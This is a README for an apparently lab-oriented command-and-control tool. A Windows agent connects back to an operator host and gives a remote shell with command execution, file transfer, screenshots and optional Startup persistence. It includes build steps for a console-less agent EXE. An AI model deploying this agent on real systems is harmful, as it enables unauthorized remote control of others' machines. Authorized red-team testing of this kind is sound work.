# King — Advanced Lab C2 (Authorized Use Only)

**Strictly for authorized internal Red Team cybersecurity lab testing.**

This is an upgraded multi-agent, TLS-wrapped remote shell for Windows lab hosts. It is intentionally **not** stealthy: no AV evasion, no credential dumping, no lateral movement, no keylogging.

## Components

| File | Role |
|------|------|
| `c2_server.py` | Multi-agent operator console (TLS server) |
| `c2_agent.py` | Windows agent (TLS client, auto-reconnect) |
| `config.json` | Shared settings (host, port, secret, feature flags) |
| `gen_lab_cert.py` | Generates self-signed `lab_cert.pem` / `lab_key.pem` |

## Features

| Feature | Status |
|---------|--------|
| TLS 1.2+ encrypted channel | ✅ |
| SHA-256 / shared-secret token auth (inside TLS) | ✅ |
| Length-prefixed JSON framing | ✅ |
| Multi-agent sessions (`agents`, `use <id>`, `broadcast`) | ✅ |
| Heartbeat + exponential backoff reconnect | ✅ |
| `cmd <command>` → cmd.exe /c | ✅ |
| `ps <command>` → powershell.exe | ✅ |
| `sysinfo` | ✅ |
| `pslist` | ✅ |
| `kill <pid>` | ✅ |
| Chunked `upload` / `download` | ✅ (feature flag) |
| `screenshot` → PNG | ✅ (feature flag) |
| `persist` (Startup folder bat — **disabled by default**) | ✅ flag |
| Server audit log `c2_audit.log` | ✅ |
| PyInstaller one-file agent EXE | ✅ |
| AV evasion / cred dump / lateral / keylog | ❌ hard-excluded |

## Lab setup (step-by-step)

### 1. Generate TLS material (once)

```bash
python gen_lab_cert.py
# creates lab_cert.pem + lab_key.pem
```

Requires `openssl` **or** `pip install cryptography`.

### 2. Edit `config.json`

Change at minimum:

```json
"secret": "replace-with-a-long-random-lab-token"
```

Optional flags under `features`:

- `file_transfer` (default true)
- `screenshot` (default true)
- `persist` (default **false** — leave false unless you explicitly want a visible Startup bat)
- `agent_local_log` (default false)

### 3. Start the server (any OS with Python 3.9+)

```bash
python c2_server.py --config config.json
# or overrides:
python c2_server.py --host 0.0.0.0 --port 4443 --token "your-token"
```

Open firewall TCP **4443** (or your chosen port) on the server host.

### 4. Start the agent on the Windows lab host

Copy `c2_agent.py` + `config.json` (and optionally the cert if you enable verify).

```bash
python c2_agent.py --host <SERVER_IP> --port 4443 --token "your-token"
```

Lab TLS verify is **off** by default (`tls.verify_agent: false`) with a console warning. For stricter labs, set verify true and trust the self-signed cert.

### 5. Operator commands

```
c2[-]> agents
c2[-]> use <agent_id>
c2[abc123]> cmd whoami
c2[abc123]> ps Get-Date
c2[abc123]> sysinfo
c2[abc123]> pslist
c2[abc123]> kill 1234
c2[abc123]> upload ./payload.txt C:\\Users\\Public\\payload.txt
c2[abc123]> download C:\\Users\\Public\\payload.txt
c2[abc123]> screenshot
c2[abc123]> broadcast sysinfo
c2[abc123]> exit
```

Downloads land in `./downloads/<agent_id>_<filename>` on the server host.

## Build standalone agent EXE (on Windows)

```bash
pip install pyinstaller
# optional for Pillow screenshot path:
pip install pillow

pyinstaller --onefile --noconsole --name c2_agent c2_agent.py
# → dist\\c2_agent.exe

# Run:
dist\\c2_agent.exe --host <SERVER_IP> --port 4443 --token "your-token"
```

Console build for debugging:

```bash
pyinstaller --onefile --console --name c2_agent c2_agent.py
```

Place `config.json` next to the EXE or pass flags.

## Protocol notes

- Transport: TCP + optional TLS.
- Framing: 4-byte big-endian length + UTF-8 JSON body (max 32 MiB).
- Auth frame: `{ "type":"auth", "token":"...", "agent_id":"...", "hostname":"...", ... }`
- Commands: `{ "type":"exec", "mode":"cmd"|"ps", "cmd":"...", "timeout":120 }`
- File chunks: base64 payloads with `seq` / `total` / `done`.
- Heartbeat: server `ping` → agent `pong`.

## Safety controls (hard-coded design)

- No process injection, no AMSI/ETW patching, no parent spoofing.
- No LSASS / SAM / DPAPI / browser credential access helpers.
- No lateral movement modules (WMI, PsExec, SMB, etc.).
- No keylogger or clipboard stealer.
- `persist` is a **visible** Startup-folder `.bat` and defaults **off**.
- Commands are limited to `cmd.exe`, `powershell.exe`, `taskkill`, and the documented built-in modules above.
- Audit log records agent id, IP, command, exit code, output size and hash.

## Warning

**Authorized internal lab use only.**  
Do not deploy on production networks or systems you do not own / are not authorized to test.  
The operators of this channel own all decisions about deployment and scope.
